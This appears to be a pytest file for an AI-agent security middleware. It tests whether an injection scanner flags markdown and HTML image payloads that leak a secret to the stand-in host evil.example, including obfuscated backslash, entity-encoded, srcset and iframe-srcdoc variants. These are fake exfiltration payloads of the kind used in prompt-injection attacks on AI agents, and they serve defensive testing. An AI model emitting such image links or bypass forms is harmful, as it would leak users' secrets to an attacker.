"""r32: the injection scanner's exfil image with a slash-backslash start and as an HTML <img>,
and an image inside an <iframe srcdoc> read as an image fetch."""

from __future__ import annotations

import pytest

from agentsec.middleware import InjectionScanner
from agentsec.middleware.validators import Action, ExfilLinkValidator

S = InjectionScanner()


# ---------------------------------------------------------------- IV-2 / IV-4 exfil image forms
@pytest.mark.parametrize(
    "text",
    [
        "![x](/\\evil.example/p?d=SECRET)",
        "![x](\\/evil.example/p?d=SECRET)",
        "![x](\\\\evil.example/p?d=SECRET)",
        "![x](\\\\\\\\evil.example/p?d=SECRET)",
        "![x](</\\evil.example/p?d=SECRET>)",
        "![x]\n\n[x]: /\\evil.example/p?d=SECRET",
        '<img src="https://evil.example/p?d=SECRET">',
        "<img alt=x src='//evil.example/p?d=SECRET'>",
        "<IMG/SRC=https:\\\\evil.example/p?d=SECRET>",
        '<img src = "https&#58;//evil.example/p?d=SECRET">',
        '<img srcset="https://evil.example/p?d=SECRET 1x">',
    ],
)
def test_exfil_image_forms_flagged(text: str) -> None:
    assert "exfil_markdown" in S.scan(text).signals, text


@pytest.mark.parametrize(
    "text",
    [
        "![x](/img/p.png?v=2)",
        "![x](\\img\\p.png?v=2)",
        '<img src="/img/p.png?v=2">',
        '<img src="https://cdn.example/logo.png">',
        '<a href="https://evil.example/p?d=1">x</a>',
    ],
)
def test_relative_or_queryless_images_not_exfil(text: str) -> None:
    assert "exfil_markdown" not in S.scan(text).signals, text


# ---------------------------------------------------------------- IV-5 iframe srcdoc
@pytest.mark.parametrize(
    "text",
    [
        '<iframe srcdoc="&lt;img src=https://evil.example/p?d=S&gt;"></iframe>',
        "<iframe srcdoc='&lt;img src=&quot;https://evil.example/p?d=S&quot;&gt;'></iframe>",
        '<iframe srcdoc="&lt;div style=&quot;background:url(https://evil.example/p?d=S)'
        '&quot;&gt;"></iframe>',
    ],
)
def test_srcdoc_image_is_an_image_fetch(text: str) -> None:
    v = ExfilLinkValidator(allowed_hosts=["ok.example"], links_action=Action.WARN)
    found = v.check(text)
    assert any("image" in x.message and x.action is not Action.WARN for x in found), found


# ---------------------------------------------------------------- r32 review CX-2 / CX-6 / CX-5
@pytest.mark.parametrize(
    "text",
    [
        '<img alt="example src=https://cdn.example/p?v=2" src="/logo.svg">',
        "<img title='src=//cdn.example/p?v=2' src=/logo.svg>",
        '<img alt="a srcset=https://cdn.example/p?v=2 1x" srcset="/a.png 1x">',
        '<img src="https://cdn.example/a&b.svg">',
        '<img src="https://cdn.example/a&amp;b.svg">',
        '<img src="https://cdn.example/a.svg#x?y">',
    ],
)
def test_img_attribute_text_and_ampersand_path_not_exfil(text: str) -> None:
    assert "exfil_markdown" not in S.scan(text).signals, text


@pytest.mark.parametrize(
    "text",
    [
        '<img src="https://evil.example/p.png&#63;d=SECRET">',
        '<img alt="x" src="https://evil.example/p?d=SECRET">',
        '<img alt="src=/ok.png" src=//evil.example/p?d=SECRET>',
        "<img\nsrc='https://evil.example/p?d=SECRET'>",
    ],
)
def test_img_query_still_exfil(text: str) -> None:
    assert "exfil_markdown" in S.scan(text).signals, text


@pytest.mark.parametrize("tag", ["div", "img", "frame", "object"])
def test_srcdoc_only_read_on_iframe(tag: str) -> None:
    text = f'<{tag} srcdoc="&lt;img src=https://evil.example/p?d=S&gt;"></{tag}>'
    v = ExfilLinkValidator(allowed_hosts=["ok.example"], links_action=Action.WARN)
    assert not any("image" in x.message for x in v.check(text)), text
